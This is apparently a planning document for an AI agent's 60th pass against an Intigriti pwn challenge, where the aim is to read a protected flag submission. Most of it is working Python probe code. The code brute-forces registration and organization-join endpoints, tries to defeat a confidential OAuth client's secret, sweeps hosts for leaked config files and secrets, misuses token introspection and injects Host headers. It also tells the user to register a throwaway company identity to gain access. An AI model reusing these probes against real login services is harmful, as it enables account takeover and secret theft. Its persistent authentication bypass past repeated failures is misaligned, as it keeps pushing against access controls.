# Pass 60 — Stop Being Researcher

**Target:** `FLAGPROJECT-MSH5B19R` — €51,337 (or 25k — either works).
**Branch:** `claude/jsonrpc-relay-resilience-yhzj9q`
**Context after 59 passes:** The sandbox issues IdP-signed codes for `bff-company` with `company_api` scope. `bff-company`'s client_secret is the only blocker. Everything else is noise.

**Two paths, in parallel. Primary: stop being a researcher. Secondary: crack the secret.**

---

## Path P — Become a company user (user step, then VM step)

### P1 — User action (browser, ~5 minutes)

In an incognito browser:

1. Open `https://login.pwn.intigriti.rocks/Account/Register?type=company`
2. Fill with a fresh identity:
   - **Email:** any address you control (gmail alias `+company` suffix works if Intigriti doesn't split on `+`)
   - **Phone:** a working format — Belgian `+32` or whatever the form validates (the earlier attempt failed phone validation)
   - **Password:** anything sane
   - **Company name:** anything like "testco-pwn-<random>"
3. Solve reCAPTCHA.
4. If registration completes and you land on a dashboard, log in.
5. Once logged in to `app.pwn.intigriti.rocks/company/` (or wherever it lands), export the new session cookies (BFF + IdP) to:
   - `/home/ubuntu/intigriti-pwn-creds/company.cookies` (researcher-side: for `app.pwn.intigriti.rocks`)
   - `/home/ubuntu/intigriti-pwn-creds/company-idp.cookies` (IdP-side: for `login.pwn.intigriti.rocks`)

**Report back when cookies are exported.** If registration blocks (phone validation, email already taken, classifier), we pivot to P2's alternatives.

### P2 — Fallback: alternate registration shapes (if P1 blocks)

Have the VM test these variations (SAFE to probe without committing):

```python
# Probe what the backend would accept — without submitting a real registration
for url_variant in [
    '/Account/Register?type=company',
    '/Account/Register?type=Company',
    '/Account/Register?accountType=company',
    '/Account/Register?role=company',
    '/Account/CompanyRegister',
    '/Account/RegisterCompany',
    '/company/register',
    '/signup?type=company',
]:
    r = await req('GET', f'https://login.pwn.intigriti.rocks{url_variant}')
    # Look for form fields, hidden values, CSRF tokens
    if r['status'] == 200 and 'company' in r['body'].lower():
        print(f"  {url_variant}: HAS COMPANY FORM")
```

Also: check if Intigriti's OWN email domain (`@intigriti.com`, `@intigriti.be`) triggers different behavior during registration — sometimes platforms auto-provision staff roles on their own domain.

### P3 — Once company cookies land, go straight for the flag

```python
# Load company.cookies into the browser context
await page.goto('https://app.pwn.intigriti.rocks/company/')

# Immediately try each shape of the flag read
for url in [
    'https://api.pwn.intigriti.rocks/external/company/v2.1/submissions/FLAGPROJECT-MSH5B19R',
    'https://api.pwn.intigriti.rocks/external/company/v2.0/submissions/FLAGPROJECT-MSH5B19R',
    'https://api.pwn.intigriti.rocks/external/company/v1/submissions/FLAGPROJECT-MSH5B19R',
    'https://app.pwn.intigriti.rocks/api/core/company/submissions/FLAGPROJECT-MSH5B19R',
    'https://app.pwn.intigriti.rocks/api/core/company/submission/FLAGPROJECT-MSH5B19R',
]:
    r = await req('GET', url, headers={'X-Intigriti-Username': '<new company username>'})
    print(f"  {url}: {r['status']} len={len(r['body'])}")
    if r['status'] == 200 and 'pocDescription' in r['body']:
        print(f"    !!! FLAG: {r['body']}")
        # Write flag to scratchpad and stop
```

**Note:** registering as "company" doesn't automatically grant access to `flagproject`'s submissions. It grants company-type IdP identity. If we can't read MSH5B19R directly with a fresh company account, we need to:
- Join `flagproject` organization (P4)
- Or read from a company-tier public endpoint that aggregates submission data

### P4 — Join `flagproject` as company user

If the new company account can't read MSH5B19R, see if there's a self-service to join an existing company:

```python
for ep in [
    '/api/core/company/organizations/join',
    '/api/core/company/organizations/flagproject/join',
    '/api/core/company/invitations/accept',
    '/api/core/company/organizations',
    '/api/core/company/me/organizations',
]:
    r = await req('GET', ep)
    print(f"  {ep}: {r['status']}")
    if r['status'] != 404:
        print(f"    {r['body'][:1500]}")
```

If any join endpoint accepts a POST with `{"companyHandle": "flagproject"}`, we're there.

---

## Path Q — Secret hunt, fresh angles only

Round 1 (pass 58) was a dictionary. Round 2 (pass 59 Track S') was source maps and debug endpoints. Round 3 below attacks angles we haven't touched.

### Q1 — Confidential → public coercion via omitted secret

Some Duende configs allow a confidential client to be treated as public IF no client_secret is sent AND PKCE is present. We've been SENDING secrets; try OMITTING it entirely.

```python
code = '<a fresh bff-company code from /connect/authorize with claims= payload>'
verifier = '<the PKCE verifier from that flow>'

for body in [
    # Omit client_secret entirely — not empty string, absent
    {'grant_type': 'authorization_code', 'code': code, 'client_id': 'bff-company',
     'code_verifier': verifier, 'redirect_uri': 'https://app.pwn.intigriti.rocks/signin-oidc-company'},
    # Empty string secret (some libs treat this differently from omitted)
    {'grant_type': 'authorization_code', 'code': code, 'client_id': 'bff-company',
     'client_secret': '', 'code_verifier': verifier,
     'redirect_uri': 'https://app.pwn.intigriti.rocks/signin-oidc-company'},
    # client_assertion instead (private_key_jwt auth — tests if client supports it)
    {'grant_type': 'authorization_code', 'code': code, 'client_id': 'bff-company',
     'client_assertion_type': 'urn:ietf:params:oauth:client-assertion-type:jwt-bearer',
     'client_assertion': '<unsigned jwt>',
     'code_verifier': verifier,
     'redirect_uri': 'https://app.pwn.intigriti.rocks/signin-oidc-company'},
]:
    r = await req('POST', 'https://login.pwn.intigriti.rocks/connect/token',
        headers={'Content-Type': 'application/x-www-form-urlencoded'},
        body=urllib.parse.urlencode(body))
    print(f"  body keys={list(body.keys())}: {r['status']} {r['body'][:300]}")
    await asyncio.sleep(2.5)
```

If any returns `invalid_grant` (instead of `invalid_client`), we have the right auth — it's just a spent code. Mint a fresh one and rerun.

### Q2 — `client_credentials` grant directly on bff-company

We've been trying `authorization_code`. Bff-company might also allow `client_credentials`:

```python
for secret_variant in ['', 'public', 'bff-company']:
    r = await req('POST', 'https://login.pwn.intigriti.rocks/connect/token',
        headers={'Content-Type': 'application/x-www-form-urlencoded'},
        body=urllib.parse.urlencode({
            'grant_type': 'client_credentials',
            'client_id': 'bff-company',
            'client_secret': secret_variant,
            'scope': 'company_api',
        }))
    print(f"  cc secret={secret_variant!r}: {r['status']} {r['body'][:300]}")
    await asyncio.sleep(2.5)
```

### Q3 — Secret-leak on ALL hosts

The VM tested config paths on `app.pwn`. It did NOT exhaustively test them on `login.pwn`, `api.pwn`, or the raw EKS node endpoints behind them:

```python
CONFIG_PATHS_V2 = [
    '/appsettings.json', '/appsettings.Production.json', '/appsettings.Development.json',
    '/web.config', '/hostsettings.json', '/Clients.json', '/Config/clients.json',
    '/ConnectionStrings.json',
    '/.env', '/.env.production',
    '/config.xml', '/proxy.conf.json',
    '/robots.txt', '/sitemap.xml',  # sometimes leak paths
    '/.git/config', '/.git/HEAD', '/.git/logs/HEAD',
    '/.DS_Store', '/backup.tar.gz', '/backup.zip',
]
for host in ['https://api.pwn.intigriti.rocks',
             'https://login.pwn.intigriti.rocks',
             'https://embedded.pwn.intigriti.rocks']:
    for p in CONFIG_PATHS_V2:
        r = await req('GET', host + p)
        if r['status'] == 200 and len(r['body']) > 20:
            # Not a catch-all — inspect
            print(f"  {host}{p}: {r['status']} len={len(r['body'])}")
            if 'secret' in r['body'].lower() or 'client_id' in r['body'].lower():
                print(f"    !!! CONFIG CONTENT: {r['body'][:2000]}")
        await asyncio.sleep(2.5)
```

### Q4 — `/connect/introspect` with a misuse payload

Introspect normally needs client auth, but malformed/creative calls sometimes leak info:

```python
for body in [
    {'token': '<any valid or invalid token>'},
    {'token': 'x', 'client_id': 'bff-company'},
    {'token': 'x', 'client_id': 'bff-company', 'client_secret': ''},
]:
    r = await req('POST', 'https://login.pwn.intigriti.rocks/connect/introspect',
        headers={'Content-Type': 'application/x-www-form-urlencoded'},
        body=urllib.parse.urlencode(body))
    print(f"  {body}: {r['status']} {r['body'][:300]}")
    await asyncio.sleep(2.5)
```

### Q5 — Host header injection on IdP

```python
for host_header in [
    'admin.login.pwn.intigriti.rocks',
    'internal.login.pwn.intigriti.rocks',
    'localhost',
    '127.0.0.1',
    'login.intigriti.com',  # prod host spoof
]:
    r = await req('GET',
        'https://login.pwn.intigriti.rocks/.well-known/openid-configuration',
        headers={'Host': host_header})
    if r['status'] != 200:
        print(f"  Host={host_header}: {r['status']} {r['body'][:500]}")
    await asyncio.sleep(2.5)
```

### Q6 — Check if our `/Account/Manage` page reveals linked clients

Pass 58 found `/Account/Manage` returns 12KB authenticated. The VM never dissected it:

```python
r = await req('GET', 'https://login.pwn.intigriti.rocks/Account/Manage')
# Parse out every form action, every anchor href, every data-* attribute
# specifically look for "clients", "applications", "integrations", "api"
print(r['body'])
```

---

## Reporting rules

**Path P takes priority.** The user action is ~5 minutes in a browser. If P1 produces company cookies, everything else becomes moot — jump straight to P3/P4.

If P1 blocks, Path Q runs. Report each Q sub-step's result verbatim. No "closed" returns.

---

## Operational

- Branch: `claude/jsonrpc-relay-resilience-yhzj9q`
- Rate: 1 req/2.5s minimum
- Headers: `X-Intigriti-Username: <whatever new username>`
- Cookies: main.cookies + idp.cookies for researcher-side probes; company.cookies + company-idp.cookies if P1 succeeds
- Flag string → scratchpad only
- New account credentials → scratchpad only

**The user registers. The VM exchanges. The flag ends up in scratchpad. Done.**
